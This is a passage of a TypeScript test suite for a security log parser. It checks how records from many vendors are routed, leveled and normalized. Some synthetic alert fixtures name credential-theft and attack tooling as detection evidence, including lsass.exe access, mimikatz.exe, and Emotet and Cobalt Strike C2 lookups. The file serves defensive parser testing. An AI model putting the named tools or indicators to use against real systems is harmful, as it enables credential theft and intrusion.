  ok(/lsass\.exe/.test(String(tm?.message ?? "")),
    `3bj: Trend Micro — what the process reached into is the evidence (got ${tm?.message})`);

  const te: any = parseLogLine(JSON.stringify({ thousandeyes: true, testId: 88213,
    testName: "BGP - acme.com prefix", alertType: "BGP", ruleName: "Route Leak Detected",
    severity: "critical", active: 1, prefix: "203.0.113.0/24",
    expectedOrigin: "64500", observedOrigin: "65001" }));
  ok(String(te?.parserUsed ?? "") !== "json" && String(te?.parserUsed ?? "") !== "raw",
    `3bj: ThousandEyes — a BGP alert reaches a parser (got ${te?.parserUsed})`);
  ok(/203\.0\.113\.0\/24/.test(String(te?.message ?? "")) && /65001/.test(String(te?.message ?? "")),
    `3bj: ThousandEyes — the prefix and who originated it ARE the alert (got ${te?.message})`);

  const bnd: any = parseLogLine(JSON.stringify({ boundary: true, id: "9f2b", type: "observation",
    data: { request_info: { method: "POST", path: "/v1/sessions" },
      auth: { user_email: "jrivera@acme.com", grants: [{ grant: "type=target;actions=authorize-session" }] },
      request: { details: { target_id: "ttcp_prod_db" } }, response: { status: 200 } } }));
  ok(/boundary/i.test(String(bnd?.source ?? "")),
    `3bj: Boundary — a session-broker record reaches its own parser (got ${bnd?.parserUsed})`);
  ok(bnd?.user === "jrivera@acme.com" && /ttcp_prod_db/.test(String(bnd?.message ?? "")),
    `3bj: Boundary — who was granted access to which target (user=${bnd?.user})`);
}


// ── 3bk. Nine products from the backup/storage/SaaS batch ──────────────────
// Two of these are the stated-severity defect again — Rubrik and Veeam both
// write their severity down and both parsers ignored it — which gate 3be could
// not have caught, because it scans the CORPUS and neither product has a
// corpus record. The scan and the probes cover different ground; neither
// replaces the other.
{
  // An immutability platform: a SUCCESSFUL retention-lock removal is the
  // alarming case, and level came only from whether the operation failed.
  const rbk: any = parseLogLine(JSON.stringify({ rubrik: true, id: "9f2b",
    eventType: "Security", eventName: "RetentionLockModified", severity: "Critical",
    objectName: "prod-fileset", objectType: "Fileset", userName: "svc_rubrik",
    message: "Retention lock disabled on SLA Domain Gold", status: "Success" }));
  ok(rbk?.level === "error",
    `3bk: Rubrik — a CRITICAL retention-lock removal is not info because it SUCCEEDED (got ${rbk?.level})`);
  ok(/Retention lock disabled/.test(String(rbk?.message ?? "")) && rbk?.user === "svc_rubrik",
    `3bk: Rubrik — what changed and who changed it both survive (got ${rbk?.message})`);

  const vee: any = parseLogLine(JSON.stringify({ veeam: true, EventId: 41000,
    EventType: "BackupJobFinished", JobName: "Prod-SQL-Daily", JobResult: "Failed",
    Severity: "Error", RepositoryName: "Immutable-Repo-01", ObjectName: "SQL-PROD-01",
    ErrorMessage: "Repository immutability period modified", InitiatedBy: "ACME\\svc_backup" }));
  ok(vee?.level === "error",
    `3bk: Veeam — PascalCase Severity is read, so a failed job is not info (got ${vee?.level})`);
  ok(/immutability period modified/.test(String(vee?.message ?? "")) && vee?.user === "svc_backup" && vee?.fields?.userDomain === "ACME",
    `3bk: Veeam — the failure reason and the initiator survive (got ${vee?.message})`);

  // Two records that reached no parser at all.
  const na: any = parseLogLine(JSON.stringify({ netapp: true, ontap_version: "9.14",
    event: "wafl.vol.autoSize.fail", severity: "ERROR", node: "ontap-node-01",
    vserver: "svm_finance", volume: "vol_payroll", user: "ACME\\jrivera",
    client_ip: "10.4.2.19", operation: "delete", path: "/vol_payroll/2026/Q3",
    result: "denied" }));
  ok(/netapp/i.test(String(na?.source ?? "")),
    `3bk: NetApp — a path naming the volume directly still parses (got ${na?.parserUsed})`);
  ok(/^(?:block|deny)/i.test(String(na?.action ?? "")) && /vserver=svm_finance/.test(String(na?.message ?? "")),
    `3bk: NetApp — a DENIED delete carries a verdict and names the storage VM (action=${na?.action})`);

  const jf: any = parseLogLine(JSON.stringify({ jfrog: true, artifactory: true,
    event_type: "denied_login", repo_path: "docker-prod/payments/latest",
    user: "anonymous", ip: "203.0.113.44", method: "GET", response_code: 403 }));
  ok(/artifactory/i.test(String(jf?.source ?? "")),
    `3bk: Artifactory — the access-log spelling reaches a parser (got ${jf?.parserUsed})`);
  ok(jf?.level !== "info" && /docker-prod/.test(String(jf?.message ?? "")),
    `3bk: Artifactory — a 403 on a production registry is not routine (level=${jf?.level})`);

  const fr: any = parseLogLine(JSON.stringify({ forgerock: true,
    eventName: "AM-SELF-SERVICE-UNAUTHORIZED", transactionId: "9f2b",
    component: "Authentication", realm: "/alpha", principal: ["jrivera"], result: "FAILED",
    http: { request: { remoteAddress: "203.0.113.44", method: "POST", path: "/am/json/authenticate" } },
    response: { status: "FAILED", statusCode: "401" }, level: "ERROR" }));
  ok(fr?.user === "jrivera" && fr?.sourceIp === "203.0.113.44",
    `3bk: ForgeRock — the principal and the client address are nested, not flat (user=${fr?.user} ip=${fr?.sourceIp})`);

  const tf: any = parseLogLine(JSON.stringify({ terraform_cloud: true, id: "9f2b",
    type: "Change", auth: { accessor_id: "user-9f2b", description: "jrivera", type: "Client" },
    resource: { id: "ws-9f2b", type: "workspace", action: "destroy",
      meta: { workspace_name: "prod-network", organization_name: "acme" } } }));
  ok(tf?.user === "jrivera" && /prod-network/.test(String(tf?.message ?? "")),
    `3bk: Terraform Cloud — a workspace DESTROY names the workspace and who ran it (got ${tf?.message})`);
  ok(tf?.level !== "info",
    `3bk: Terraform Cloud — destroying a workspace tears down what it manages (got ${tf?.level})`);

  const sl: any = parseLogLine(JSON.stringify({ slack: true, id: "9f2b", date_create: 1786518300,
    action: "file_downloaded",
    actor: { type: "user", user: { id: "U9F2B", name: "J Rivera", email: "jrivera@acme.com" } },
    entity: { type: "file", file: { id: "F9F2B", name: "Q4-financials.xlsx" } },
    context: { location: { type: "workspace", id: "T9F2B", name: "Acme" }, ip_address: "203.0.113.44" } }));
  ok(/Q4-financials\.xlsx/.test(String(sl?.message ?? "")),
    `3bk: Slack — WHICH file was downloaded is the content of the record (got ${sl?.message})`);

  const atl: any = parseLogLine(JSON.stringify({ atlassian: true, id: "9f2b", type: "audit-record",
    attributes: { action: "user_granted_product_access",
      actor: { id: "a9f2b", email: "admin@acme.com" },
      context: [{ id: "c9f2b", type: "user", attributes: { email: "contractor@vendor.example" } }],
      location: { ip: "203.0.113.44" },
      changedValues: [{ key: "product", from: "none", to: "jira-admin" }] } }));
  ok(/contractor@vendor\.example/.test(String(atl?.message ?? "")) && /jira-admin/.test(String(atl?.message ?? "")),
    `3bk: Atlassian — who received the grant and what they got (got ${atl?.message})`);
  ok(atl?.level !== "info",
    `3bk: Atlassian — granting product access is a privilege change (got ${atl?.level})`);

  const ist: any = parseLogLine(JSON.stringify({ istio: true, method: "POST",
    path: "/api/v1/secrets", protocol: "HTTP/2", response_code: 403, response_flags: "RBAC",
    downstream_remote_address: "10.244.1.9:41234", "x-forwarded-for": "10.244.1.9",
    source_workload: "payments-api", destination_workload: "vault" }));
  ok(ist?.sourceIp === "10.244.1.9",
    `3bk: Istio — the caller's address is in downstream_remote_address as ip:port (got ${ist?.sourceIp})`);
}


// ── 3bl. A parser's guard and its DISPATCH pre-filter must agree ───────────
// The dispatch chain carries its own copy of each parser's guard as a cheap
// pre-filter. Widening the parser alone therefore changes nothing — the parser
// is never called. Both Meraki and Radware were fixed twice before this was
// noticed: once in the parser, uselessly, and once in the chain.
//
// The two are checked here through the FULL chain, which is the only place the
// disagreement is visible; a direct call to either parser passed throughout.
{
  const merakiIds = "2026-08-20T10:40:00Z mx-branch-01 events type=ids_alerted signature=1:2019401:3 priority=1 timestamp=1786606800.0 dhost=00:1A:2B:3C:4D:5E direction=ingress protocol=tcp src=203.0.113.9:51122 dst=10.4.2.19:445 message: OS-WINDOWS Microsoft Windows SMB remote code execution attempt";
  const mk: any = parseLogLine(merakiIds);
  ok(String(mk?.source ?? "") === "meraki",
    `3bl: a Meraki IDS alert routes to Meraki through the full chain (got ${mk?.parserUsed})`);
  ok(mk?.level === "error" && mk?.category === "ids",
    `3bl: Meraki — priority=1 is the most severe Snort band, not info (level=${mk?.level} cat=${mk?.category})`);
  ok(/SMB remote code execution/.test(String(mk?.message ?? "")),
    `3bl: Meraki — the signature text is the detection (got ${mk?.message})`);

  const radware = '2026-08-20T10:35:00Z dp-01 DefensePro: attack-id=88213, attack-name="HTTP Flood", policy="Web-Prod", threat-category="DoS", action="drop", src-addr=203.0.113.9, dst-addr=198.51.100.20, dst-port=443, protocol=tcp, risk=High, radware-attack-status=ongoing';
  const rw: any = parseLogLine(radware);
  ok(/radware/i.test(String(rw?.source ?? "")),
    `3bl: a Radware DefensePro mitigation is not filed as Check Point (got ${rw?.source})`);

  // …and the two over-broad alternatives that caused the mis-claims must stay
  // shut. `ds_` as a SUBSTRING and a quoted firewall verdict are not vendor
  // markers.
  const notTrend: any = parseLogLine("2026-08-20T11:00:00Z gw-01 events type=ids_alerted signature=1:1:1 src=1.2.3.4 dst=5.6.7.8");
  ok(!/trend/i.test(String(notTrend?.source ?? "")),
    `3bl: "ds_" inside another vendor's word is not a Deep Security event code (got ${notTrend?.source})`);
  const notCp: any = parseLogLine('2026-08-20T11:01:00Z fw-01 SomeVendor: action="Drop" src-addr=1.2.3.4 dst-addr=5.6.7.8');
  ok(!/checkpoint/i.test(String(notCp?.source ?? "")),
    `3bl: a quoted firewall verdict alone is not a Check Point marker (got ${notCp?.source})`);
}


// ── 3bm. Nine more products from the network/NDR batch ─────────────────────
{
  const dt: any = parseLogLine(JSON.stringify({ darktrace: true, uuid: "9f2b",
    modelName: "Antigena / Network / External Threat / Antigena Suspicious File Block",
    score: 0.92, pbid: 88213, device: { hostname: "FIN-WKS-0442", ip: "10.4.2.19" },
    action: "Block matching connections", actionStatus: "active",
    destination: "198.51.100.7", threatLevel: "Critical" }));
  ok(/^(?:block|quarantine)/i.test(String(dt?.action ?? "")),
    `3bl: Darktrace — an ANTIGENA response that blocked a connection carries that verdict (got ${dt?.action})`);
  ok(dt?.destinationIp === "198.51.100.7",
    `3bm: Darktrace — the Antigena destination spelling is read (got ${dt?.destinationIp})`);

  const cp: any = parseLogLine("2026-08-20T10:05:00Z cppm01 ClearPass: Common.Username=jrivera, Auth.Source=AD, Auth.Service=802.1X Wireless, Auth.Status=Deny, Common.Error-Description=Client did not respond to challenge, Common.NAS-IP-Address=10.9.0.5, Common.Client-Mac-Address=001a2b3c4d5e");
  ok(/clearpass/i.test(String(cp?.source ?? "")),
    `3bm: ClearPass — the vendor's own parser wins over the generic RADIUS reader (got ${cp?.source})`);
  ok(cp?.user === "jrivera" && /^(?:block|deny)/i.test(String(cp?.action ?? "")),
    `3bm: ClearPass — namespaced keys resolve, so a DENY has a user and a verdict (user=${cp?.user} action=${cp?.action})`);
  ok(/did not respond to challenge/.test(String(cp?.message ?? "")),
    `3bm: ClearPass — the failure reason is a sentence and must not stop at the first space (got ${cp?.message})`);

  const a10: any = parseLogLine(JSON.stringify({ a10: true, device: "thunder-adc-01",
    log_type: "ddos", event: "zone_entering_mitigation", zone: "web-prod",
    dst_ip: "198.51.100.20", attack_type: "syn-flood", pps: 4200000,
    severity: "critical", action: "drop" }));
  ok(/a10/i.test(String(a10?.source ?? "")),
    `3bm: A10 — Thunder's own field spellings reach a parser (got ${a10?.parserUsed})`);
  ok(/syn-flood/.test(String(a10?.message ?? "")) && a10?.level === "error",
    `3bm: A10 — the attack type and its severity survive (got ${a10?.message})`);

  const ns: any = parseLogLine(JSON.stringify({ netscout: true, arbor: true, alert_id: 88213,
    alert_type: "dos_host_detection", importance: "high", managed_object: "acme-prod",
    host_address: "198.51.100.20", max_impact_bps: 8400000000,
    misuse_types: ["SYN Flood"], mitigation_status: "auto-mitigation-started" }));
  ok(/id=88213/.test(String(ns?.message ?? "")) && ns?.destinationIp === "198.51.100.20",
    `3bm: NetScout — the alert id and the victim are the record (got ${ns?.message})`);

  const bc: any = parseLogLine(JSON.stringify({ bluecat: true, event_type: "dns_query",
    client_ip: "10.4.2.19", query_name: "dga-8821388213.example", query_type: "A",
    response_code: "NXDOMAIN", policy: "Threat Protection", threat_category: "DGA",
    action: "blocked", severity: "high" }));
  ok(/dga-8821388213\.example/.test(String(bc?.message ?? "")) && /^(?:block|quarantine)/i.test(String(bc?.action ?? "")),
    `3bm: BlueCat — which name was queried, and that it was refused (action=${bc?.action})`);

  const gm: any = parseLogLine(JSON.stringify({ gigamon: true, appName: "TLS",
    eventType: "app_metadata", srcIp: "10.4.2.19", dstIp: "198.51.100.7",
    tlsVersion: "TLSv1.0", tlsCipher: "TLS_RSA_WITH_RC4_128_SHA",
    certSubject: "*.evil.example", ja3: "e7d705a3286e19ea42f587b344ee6865" }));
  ok(/TLSv1\.0/.test(String(gm?.message ?? "")) && /evil\.example/.test(String(gm?.message ?? "")),
    `3bm: Gigamon — the extracted metadata IS the value of the product (got ${gm?.message})`);
  ok(gm?.sourceIp === "10.4.2.19" && gm?.destinationIp === "198.51.100.7",
    `3bm: Gigamon — camelCase endpoint spellings are read (src=${gm?.sourceIp})`);
}


// ── 3bn. Two more products deriving a verdict they cannot issue ────────────
// A QRadar OFFENSE is a correlation result and an OCI audit record is an API
// call; neither product enforces anything at the point these records describe.
// QRadar computed allow/deny from the offense MAGNITUDE and filed every CLOSED
// offense as "allow" — which reads as "this was permitted". OCI filed every
// successful call as "allow", which hid the operation: a DELETE of an IAM user
// reported `action: allow`, so a rule looking for user deletion could not see
// it. A refusal IS a real verdict and is kept.
{
  const qr: any = parseLogLine(JSON.stringify({ qradar: true, id: 88213,
    description: "Multiple Failed Logins Followed by Success", magnitude: 9,
    credibility: 8, relevance: 7, severity: 9, status: "OPEN", offense_type: 3,
    offense_source: "jrivera", event_count: 4210 }));
  ok(qr?.action === undefined || qr?.action === null || qr?.action === "",
    `3bn: QRadar — an offense states no verdict (got ${qr?.action})`);
  ok(qr?.level === "error",
    `3bn: QRadar — a magnitude-9 offense is still severe (got ${qr?.level})`);

  const del: any = parseLogLine(JSON.stringify({
    eventType: "com.oraclecloud.identitycontrolplane.deleteuser",
    source: "identitycontrolplane", eventTime: "2026-08-21T09:20:00Z",
    data: { compartmentName: "acme-prod",
      identity: { principalName: "jrivera", ipAddress: "203.0.113.44" },
      request: { action: "DELETE", path: "/20160918/users/ocid1.user.oc1..b" },
      response: { status: "204" } }, eventID: "9f2b" }));
  ok(!/^allow$/i.test(String(del?.action ?? "")),
    `3bn: OCI — a successful DELETE is not reported as "allow" (got ${del?.action})`);
  ok(/deleteuser/i.test(String(del?.action ?? "")),
    `3bn: OCI — the operation is what a rule keys on (got ${del?.action})`);
  ok(/principal=jrivera/.test(String(del?.message ?? "")),
    `3bn: OCI — principalName, not the absent principalId (got ${del?.message})`);
  // …and a REFUSED call keeps its denial.
  const denied: any = parseLogLine(JSON.stringify({
    eventType: "com.oraclecloud.objectstorage.deletebucket", source: "objectstorage",
    data: { compartmentName: "acme-prod", identity: { principalName: "jrivera" },
      request: { action: "DELETE" },
      response: { status: "401", message: "NotAuthenticated" } }, eventID: "9f2c" }));
  ok(/^(?:deny|block)/i.test(String(denied?.action ?? "")),
    `3bn: OCI — a 401 is a real refusal and keeps its verdict (got ${denied?.action})`);
}


// ── 3bo. Three products whose records were claimed or flattened ────────────
{
  const dlpLine = '2026-08-21T09:05:00Z dlp-01 SymantecDLP: Incident ID=88213, Policy="PCI Data", Rule="Credit Card Numbers", Severity=High, Sender=jrivera@acme.com, Recipient=personal@gmail.example, File Name=cards.csv, Match Count=4210, Blocked=Yes, Endpoint=WIN-FIN-0221, User=ACME\\jrivera';
  const dlp: any = parseLogLine(dlpLine);
  ok(/dlp/i.test(String(dlp?.source ?? "")),
    `3bo: Symantec DLP is not filed as Endpoint Protection — they are different products (got ${dlp?.source})`);
  ok(/^(?:block|quarantine)/i.test(String(dlp?.action ?? "")),
    `3bo: Symantec DLP — Blocked=Yes is a verdict (got ${dlp?.action})`);
  ok(/matches=4210/.test(String(dlp?.message ?? "")) && /cards\.csv/.test(String(dlp?.message ?? "")),
    `3bo: Symantec DLP — the rule, the count and the file say what left (got ${dlp?.message})`);
  // A genuine SEP detection must still route to SEP.
  const sep: any = parseLogLine("2026-08-21T09:06:00Z sepm01 SymantecServer: Security Risk Found, Risk name: Trojan.Gen, Computer: WIN-FIN-0221, User: jrivera, Action: Quarantined");
  ok(/symantec-ep|symantec/i.test(String(sep?.source ?? "")) && !/dlp/i.test(String(sep?.source ?? "")),
    `3bo: a genuine SEP detection is unaffected (got ${sep?.source})`);

  const pp: any = parseLogLine(JSON.stringify({ proofpoint: true, eventType: "maillog",
    guid: "9f2b", filter: { disposition: "reject", routeDirection: "inbound",
      modules: { dmarc: { authResults: { dmarc: "fail" } } },
      quarantine: { folder: "Quarantine", rule: "Impostor" } },
    msg: { header: { from: ['"CEO" <ceo@acme-corp.example>'], to: ["cfo@acme.com"],
      subject: ["Urgent wire"] } }, connection: { ip: "203.0.113.9", country: "ru" } }));
  ok(/^(?:block|quarantine|reject)/i.test(String(pp?.action ?? "")) && pp?.level !== "info",
    `3bo: Proofpoint — a REJECTED impostor mail carries its disposition (action=${pp?.action} level=${pp?.level})`);
  ok(/Urgent wire/.test(String(pp?.message ?? "")) && pp?.sourceIp === "203.0.113.9",
    `3bo: Proofpoint — the record lives under filter/msg.header, not at the top level (got ${pp?.message})`);
}


// ── 3bp. The four products whose JSON reached nothing ──────────────────────
// Recorded as open debt one release ago: each product HAD a parser and every
// one was syslog-only, so the JSON form reached the generic handler unparsed.
// Three were a casing or dataset mismatch inside an existing JSON parser; the
// fourth needed the hclog envelope Consul, Nomad, Vault and Boundary share.
{
  const zpa: any = parseLogLine(JSON.stringify({ zscaler: true,
    LogTimestamp: "2026-08-21T09:10:00Z", SessionID: "9f2b", ConnectionStatus: "close",
    Username: "jrivera@acme.com", ServicePort: 443, ClientPublicIP: "203.0.113.44",
    ConnectionReason: "policy_denied", Policy: "Deny-Contractors",
    ApplicationSegmentName: "prod-db", Host: "db.prod.acme.internal" }));
  ok(/zpa/i.test(String(zpa?.source ?? "")),
    `3bp: Zscaler ZPA is a different product from the ZIA web proxy (got ${zpa?.source})`);
  ok(/^(?:deny|block)/i.test(String(zpa?.action ?? "")) && zpa?.user === "jrivera@acme.com",
    `3bp: ZPA — a policy denial to a production database has a verdict and a subject (action=${zpa?.action})`);
  ok(/prod-db/.test(String(zpa?.message ?? "")),
    `3bp: ZPA — the application segment is what access was refused TO (got ${zpa?.message})`);

  const acc: any = parseLogLine(JSON.stringify({ cloudflare: true, action: "login",
    allowed: false, app_domain: "admin.acme.com", app_uuid: "9f2b", ray_id: "9f2c",
    created_at: "2026-08-21T09:25:00Z", connection: "onetimepin", country: "RU",
    ip_address: "203.0.113.9", email: "contractor@vendor.example" }));
  ok(/access/i.test(String(acc?.source ?? "")),
    `3bp: Cloudflare Access is a different dataset from HTTP Logpush (got ${acc?.source})`);
  ok(/^(?:deny|block)/i.test(String(acc?.action ?? "")) && acc?.user === "contractor@vendor.example",
    `3bp: Access — a refused login carries its verdict and its subject (action=${acc?.action})`);
  // …and an ALLOWED login must not read as a denial.
  const ok2: any = parseLogLine(JSON.stringify({ cloudflare: true, action: "login",
    allowed: true, app_domain: "admin.acme.com", ray_id: "9f2d",
    ip_address: "10.4.2.19", email: "jrivera@acme.com" }));
  ok(/^allow/i.test(String(ok2?.action ?? "")) && ok2?.level === "info",
    `3bp: Access — an allowed login is not a denial (action=${ok2?.action})`);

  const mdfc: any = parseLogLine(JSON.stringify({
    AlertType: "SCUBA_RULE_RDP_BRUTE_FORCE", AlertDisplayName: "Suspicious authentication activity",
    Severity: "High", Status: "Active", CompromisedEntity: "prod-jump-01",
    Description: "Multiple RDP login failures then success",
    ExtendedProperties: { "Attacker IP": "203.0.113.9", "Failed attempts": "4210" },
    ProductName: "Microsoft Defender for Cloud" }));
  ok(/defender/i.test(String(mdfc?.source ?? "")),
    `3bp: Defender for Cloud — the PascalCase schema the product emits is read (got ${mdfc?.source})`);
  ok(mdfc?.sourceIp === "203.0.113.9" && mdfc?.hostname === "prod-jump-01",
    `3bp: MDFC — ExtendedProperties carries the attacker, CompromisedEntity the victim (ip=${mdfc?.sourceIp})`);
  ok(mdfc?.action === undefined || mdfc?.action === null || mdfc?.action === "",
    `3bp: MDFC — a detection product states no verdict; Active must not become "deny" (got ${mdfc?.action})`);

  const consul: any = parseLogLine(JSON.stringify({ consul: true, "@level": "warn",
    "@message": "Intention denied", "@timestamp": "2026-08-21T09:30:00Z",
    source_name: "payments-api", destination_name: "vault", intention: "deny",
    accessor_id: "acc-9f2b", remote_addr: "10.244.1.9:41234" }));
  ok(String(consul?.source ?? "") === "consul",
    `3bp: the hclog JSON envelope reaches a parser (got ${consul?.parserUsed})`);
  ok(/^(?:deny|block)/i.test(String(consul?.action ?? "")) && consul?.user === "payments-api",
    `3bp: Consul — a denied intention IS the mesh's authorization decision (action=${consul?.action})`);
  ok(consul?.sourceIp === "10.244.1.9",
    `3bp: Consul — remote_addr is "ip:port" as Envoy reports it (got ${consul?.sourceIp})`);
  // The same envelope must identify its other products rather than all reading
  // as Consul.
  const vault: any = parseLogLine(JSON.stringify({ "@level": "info",
    "@message": "core: post-unseal setup complete", "@timestamp": "2026-08-21T09:31:00Z",
    vault: true, mount_type: "kv" }));
  ok(String(vault?.source ?? "") === "vault",
    `3bp: hclog — Vault is not reported as Consul (got ${vault?.source})`);
}


// ── 3bq. A disposition is not a verdict, and open/closed invert ────────────
// `normalizeAction` maps "open" to allow and "closed" to block, because for a
// CONNECTION those are real actions. For a FINDING or a CASE they are
// dispositions, and the mapping runs backwards: a live, unremediated Tenable
// finding was filed as ALLOWED and a settled one as BLOCKED. The normaliser
// cannot tell the two apart from the value alone, so the fix belongs in the
// parsers — four of which were putting a disposition in the verdict column.
{
  const disp: Array<[string, string]> = [
    ["Tenable", JSON.stringify({ tenable: true, plugin: { id: 42873, name: "SSL Medium Strength Cipher Suites" },
      asset: { hostname: "prod-web-01", ipv4: "10.9.0.20" }, severity: "high",
      state: "OPEN", port: { port: 443, protocol: "TCP" } })],
  ];
  for (const [what, line] of disp) {
    const r: any = parseLogLine(line);
    ok(r?.action === undefined || r?.action === null || r?.action === "",
      `3bq: ${what} — a scanner's state is a disposition, not a verdict (got ${r?.action})`);
  }
  // The inversion is the point: assert it cannot come back in either direction.
  const t: any = parseLogLine(disp[0][1]);
  ok(!/^allow$/i.test(String(t?.action ?? "")),
    `3bq: an OPEN finding is never "allow" — it is the one that is NOT resolved (got ${t?.action})`);
  ok(t?.level === "error",
    `3bq: …and the severity still reaches the level (got ${t?.level})`);

  // Source-level: these four products report and enforce nothing, so none may
  // reacquire a verdict derived from a status.
  const REPORT_ONLY = new Set(["tenable-cloud", "thehive-json", "expel-json", "nagios-json"]);
  const packDir = path.join(process.cwd(), "server/parsers");
  const back: string[] = [];
  for (const f of fs.readdirSync(packDir).filter((x: string) => x.endsWith(".ts"))) {
    const lines = fs.readFileSync(path.join(packDir, f), "utf8").split("\n");
    for (let i = 0; i < lines.length; i++) {
      if (!/^\s*action:.*\b(?:obj\.state|obj\.status|obj\.Status|obj\.State)\b/.test(lines[i])) continue;
      for (let j = i; j < Math.min(i + 30, lines.length); j++) {
        const m = /parserUsed: "([^"]+)"/.exec(lines[j]);
        if (!m) continue;
        if (REPORT_ONLY.has(m[1])) back.push(`${m[1]} (${f}:${i + 1})`);
        break;
      }
    }
  }
  ok(back.length === 0,
    `3bq: no report-only product derives a verdict from a status again (${back.join(", ")})`);
}


// ── 3br. The user column must hold a person ────────────────────────────────
// A wrong user is worse than no user: an empty field cannot be counted, while a
// fabricated one is treated as a real principal by UEBA and by every
// groupBy-user rule. Two parsers were filling it from a field that names a
// MECHANISM or a CATEGORY.
{
  const s1: any = parseLogLine(JSON.stringify({ sentinelone: true, id: "9f2b",
    threatInfo: { threatName: "mimikatz.exe", classification: "Malware",
      confidenceLevel: "malicious", mitigationStatus: "not_mitigated",
      initiatedBy: "agent_policy", filePath: "C:\\Temp\\mimikatz.exe" },
    agentRealtimeInfo: { agentComputerName: "WIN-FIN-0221", agentIpV4: "10.9.4.12" } }));
  ok(s1?.user !== "agent_policy",
    `3br: SentinelOne — initiatedBy names WHAT started the detection, not WHO (got ${s1?.user})`);
  ok(s1?.hostname === "WIN-FIN-0221",
    `3br: SentinelOne — the endpoint still survives (got ${s1?.hostname})`);

  const sx: any = parseLogLine(JSON.stringify({ securonix: true,
    policyname: "Data Exfiltration - Large Upload", riskscore: 92, violator: "Users",
    accountname: "jrivera", resourcename: "Box", filename: "customer_master.csv",
    sourceipaddress: "10.4.2.19" }));
  ok(sx?.user === "jrivera",
    `3br: Securonix — "violator" is a category ("Users"/"Resources"), not a principal (got ${sx?.user})`);
}


// ── 3bs. Two records claimed by an unrelated product ───────────────────────
{
  const exa: any = parseLogLine(JSON.stringify({ exabeam: true,
    session_id: "jrivera-2026-08-22", user: "jrivera", risk_score: 142,
    num_of_reasons: 7, label: "high-risk", asset: "WIN-FIN-0221",
    top_reasons: ["Abnormal VPN country", "First access to prod-db"] }));
  ok(!/knowbe4/i.test(String(exa?.source ?? "")),
    `3bs: a UEBA session is not a phishing-training record — risk_score is universal (got ${exa?.source})`);
  ok(!/ssm/i.test(String(exa?.source ?? "")),
    `3bs: …nor an AWS SSM session — a bare session_id is not an SSM marker (got ${exa?.source})`);
  // A genuine SSM session must still route to SSM.
  const ssm: any = parseLogLine(JSON.stringify({ eventType: "StartSession",
    sessionId: "s-0abc123def456", target: "i-0abc123def456789",
    initiatorId: "jrivera", status: "Connected", documentName: "SSM-SessionManagerRunShell" }));
  ok(/ssm/i.test(String(ssm?.source ?? "") + String(ssm?.parserUsed ?? "")),
    `3bs: a genuine SSM session still routes to SSM (got ${ssm?.parserUsed})`);
  // …and a genuine KnowBe4 record still routes to KnowBe4.
  const kb: any = parseLogLine(JSON.stringify({ knowbe4: true, event_type: "phish_click",
    recipient_email: "jrivera@acme.com", campaign_name: "Q3 Invoice Lure",
    phish_link_clicked: true, risk_score: 44 }));
  ok(/knowbe4/i.test(String(kb?.source ?? "") + String(kb?.parserUsed ?? "")),
    `3bs: a genuine KnowBe4 record is unaffected (got ${kb?.parserUsed})`);

  const casb: any = parseLogLine(JSON.stringify({ symantec_casb: true, incident_id: "9f2b",
    policy_name: "Sensitive Data in Cloud", severity: "High", action_taken: "Quarantine",
    user_email: "jrivera@acme.com", cloud_app: "Google Drive", file_name: "SSN_list.xlsx",
    source_ip: "10.4.2.19" }));
  ok(!/trellix|mvision|mcafee/i.test(String(casb?.source ?? "")),
    `3bs: a Symantec CASB incident is not reported as a competitor's product (got ${casb?.source})`);
}


// ── 3bt. A generic id is not a vendor marker ───────────────────────────────
// Found by a scan rather than by hand: for each parser, a record carrying only
// that parser's OWN vendor marker plus neutral fields must not be claimed by a
// DIFFERENT vendor. 1,544 markers probed, 20 flagged, five confirmed against
// realistic records — every one a gate keyed on a field the whole industry
// emits (`device_class`, `threat_category`, `pipeline_id`, `detection_id`, a
// domain plus a verdict).
//
// Tightening them peeled: each record moved to the NEXT parser gating on a
// generic field. Asimily went NetWitness -> Datto -> Flashpoint before reaching
// its own parser, and Akamai ETP went Umbrella -> Cloud IDS -> IriusRisk before
// turning out to have no JSON parser at all. Both endpoints are asserted here,
// because stopping the wrong answers is only half the fix.
{
  const asimily: any = parseLogLine(JSON.stringify({ asimily: true,
    device_class: "Infusion Pump", device_name: "BD-Alaris-8015",
    alert_type: "Anomalous Behaviour", severity: "high", mds_score: 78,
    src_ip: "10.30.4.11", dst_ip: "198.51.100.7", manufacturer: "BD",
    site: "Hospital-A", cve_count: 12 }));
  ok(/asimily/i.test(String(asimily?.source ?? "")),
    `3bt: a medical-device alert reaches Asimily, not NetWitness/Datto/Flashpoint (got ${asimily?.source})`);

  const etp: any = parseLogLine(JSON.stringify({ akamai_etp: true, threat_id: "88213",
    eventType: "threat", threatName: "Emotet C2", action: "blocked",
    clientIp: "10.4.2.19", domain: "c2.evil.example", listName: "Akamai Malware",
    confidence: "high", severity: "critical", deviceOwner: "jrivera@acme.com" }));
  ok(/akamai/i.test(String(etp?.source ?? "")),
    `3bt: an Akamai ETP record reaches Akamai, not Umbrella/Cloud IDS/IriusRisk (got ${etp?.source})`);
  ok(/^(?:block|quarantine)/i.test(String(etp?.action ?? "")) && etp?.sourceIp === "10.4.2.19",
    `3bt: ETP — a blocked C2 lookup keeps its verdict and its client (action=${etp?.action})`);
  ok(/c2\.evil\.example/.test(String(etp?.message ?? "")),
    `3bt: ETP — the domain that was blocked is the record (got ${etp?.message})`);

  const wandera: any = parseLogLine(JSON.stringify({ wandera: true,
    threat_category: "Phishing", device_name: "iPhone-jrivera",
    user: "jrivera@acme.com", url: "http://acme-login.example/verify",
    action: "blocked", severity: "high", policy: "Block Phishing" }));
  ok(!/palo/i.test(String(wandera?.source ?? "")),
    `3bt: a Wandera mobile-threat record is not Palo Alto — threat_category is universal (got ${wandera?.source})`);

  const harness: any = parseLogLine(JSON.stringify({ harness: true,
    pipeline_id: "deploy-payments", pipeline_name: "Deploy Payments",
    status: "FAILED", triggered_by: "jrivera@acme.com", env: "prod" }));
  ok(!/gitlab/i.test(String(harness?.source ?? "")),
    `3bt: a Harness pipeline is not GitLab CI — pipeline_id is CI vocabulary (got ${harness?.source})`);

  const gigamon: any = parseLogLine(JSON.stringify({ gigamon_threatinsight: true,
    detection_id: "9f2b", rule_name: "Cobalt Strike Beacon", confidence: "high",
    severity: "critical", src_ip: "10.4.2.19", dst_ip: "198.51.100.7" }));
  ok(!/extrahop/i.test(String(gigamon?.source ?? "")),
    `3bt: a Gigamon detection is not ExtraHop — detection_id belongs to every NDR (got ${gigamon?.source})`);

  // Each tightened parser must still claim its OWN records.
  const keep: Array<[string, string]> = [
